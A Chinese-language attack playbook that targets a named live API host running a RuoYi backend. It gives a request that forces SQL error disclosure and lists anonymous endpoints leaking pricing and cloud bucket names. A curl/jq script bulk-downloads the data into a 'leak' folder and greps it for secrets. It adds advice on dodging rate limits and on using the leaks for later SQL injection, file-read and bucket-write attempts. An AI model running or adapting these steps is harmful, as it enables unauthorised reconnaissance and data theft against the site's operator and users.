# RuoYi /api/v1/keyword/page pageSize 负数 → MyBatis 异常完整回显 + 匿名白名单端点商业配置泄露

## 前置条件
- 目标为若依系（RuoYi-Vue / RuoYi-Vue-Plus）Spring Boot 后端，路径前缀 `/api/v1/`，全局异常处理器把未捕获异常原样放进 JSON `msg`。
- 无需任何 Cookie / Token：`/api/v1/keyword/page` 等端点位于安全配置的匿名白名单（permitAll）。
- 本机有 HTTP 代理时所有 curl 必须加 `--noproxy '*'`；证书问题加 `-k`。
- 部署路径线索：宝塔典型路径 `/www/wwwroot/<app>/<app>.jar`，mapper 在 jar 内 `BOOT-INF/classes!/mapper/...`。

## 复现步骤

### 1. 触发异常回显（一次请求定生死）
```
GET /api/v1/keyword/page?pageNum=1&pageSize=-1 HTTP/1.1
Host: api.jiaotuai.cn
User-Agent: $ARTEX_UA
Accept: application/json
```
期望回显（HTTP 200，注意状态码仍是 200）：
```json
{"code":500,"msg":"nested exception is org.apache.ibatis.exceptions.PersistenceException: \n### Error querying database. Cause: java.sql.SQLSyntaxErrorException: You have an error in your SQL syntax; ... near '-1' at line 1\n### The error may exist in URL [jar:file:/www/wwwroot/jiaotu/ruoyi.jar!/BOOT-INF/classes!/mapper/jiaotu/KeywordListMapper.xml]\n### SQL: select id,keywords,picture,create_time as createTime,update_time as updateTime from keyword_list order by update_time desc LIMIT ?\n### Cause: java.sql.SQLSyntaxErrorException: ...","data":null}
```
判据：`msg` 同时出现 `PersistenceException`、`SQLSyntaxErrorException`、`jar:file:`、`mapper/*.xml`、表名/列名、`LIMIT ?` 中的任意三项即成立。

### 2. 正常参数对照（排除接口本身故障）
```
GET /api/v1/keyword/page?pageNum=1&pageSize=3
→ 200 {"total":129,"rows":[{...}],"code":200,"msg":"查询成功"}
```
`pageSize=100000`、`2147483647` 也返回 200；后者一次返回全量 `total=129` 条（pageSize 只校验了类型，没有上限校验）。

### 3. 同一白名单面上的匿名商业配置
```
GET /api/v1/ai/queryModels        → 模型清单：costRadish（每张图萝卜定价）、resolutionFeeConfig（分辨率加价）、shellModelId（上游模型映射）、adapterType
GET /api/v1/productSet/init       → users/designers/platform 配置；泄露 COS bucket：jiaotu-static-1329947823、jiaotu-1329947823（ap-guangzhou）
GET /api/v1/productSet/models     → 产品/套餐展示数据
GET /api/v1/notice/getHomePopup   → 首页弹窗配置
GET /api/v1/notice/getRemind      → 提醒配置
GET /api/v1/version/latestVersion → 客户端版本
```

### 4. 批量提取脚本（curl + jq）
```bash
T=https://api.jiaotuai.cn
UA="$ARTEX_UA"
mkdir -p leak
curl -sk --noproxy '*' -A "$UA" "$T/api/v1/keyword/page?pageNum=1&pageSize=2147483647" -o leak/keywords.json
curl -sk --noproxy '*' -A "$UA" "$T/api/v1/ai/queryModels" -o leak/models.json
curl -sk --noproxy '*' -A "$UA" "$T/api/v1/productSet/init" -o leak/productset.json
curl -sk --noproxy '*' -A "$UA" "$T/api/v1/productSet/models" -o leak/products.json
jq -r '.total' leak/keywords.json
grep -RhoE '[A-Za-z0-9._-]+\.cos\.[a-z0-9-]+\.myqcloud\.com|jiaotu-[a-z]+-[0-9]+' leak/ | sort -u
# 密钥面复核（0 命中才说明是配置而非密钥）
cat leak/*.json | jq -r '..|strings' 2>/dev/null | grep -Ei 'sk-|AKID|secretKey|accessKey|apiKey|password|jdbc:|redis://|baseUrl|appKey' || echo 'no-key-material'
```

## 失败时的常见原因
1. **返回 401/403 或统一 JSON 错误**：该端点不在白名单，或网关/WAF 先拦；换 `/api/v1/keyword/page`、`/productSet/init` 这些实测匿名端点验证。
2. **pageSize=-1 返回 200 正常数据**：目标不是 RuoYi 或已做参数范围校验/异常脱敏；改测 `pageSize=0`、`-2147483648`、`orderBy` 注入串并对比响应 sha256。
3. **只回显 "系统异常" 而无堆栈**：全局异常处理器已脱敏，本条不成立；转向同应用的其它错误路径（空 body、错误类型、路径分号）。
4. **`jar:file:` 路径为空或为相对路径**：不同打包方式；仍可用 mapper 名与表结构作为后续注入/文件读取的输入。
5. **误判为 SQL 注入**：`LIMIT ?` 是预编译参数，`orderBy/sort/asc` 被忽略（注入串与基线响应 sha256 一致），本条定性为错误信息泄露。
6. **429/连接重置**：站点有按 IP 频控，单线程 3–9 秒/请求重试，勿并发。

## 影响与后续输入
- 精确定位部署方式与 jar 路径 → 为文件读取/上传/反序列化路径提供目标路径。
- 表结构与字段名 → 为后续 SQL 注入验证提供列名与查询模板。
- 定价体系、上游模型映射、提示词库、COS bucket → 竞品情报与 COS 匿名读/写验证的输入；bucket 仅供下一步验证，不代表已可写。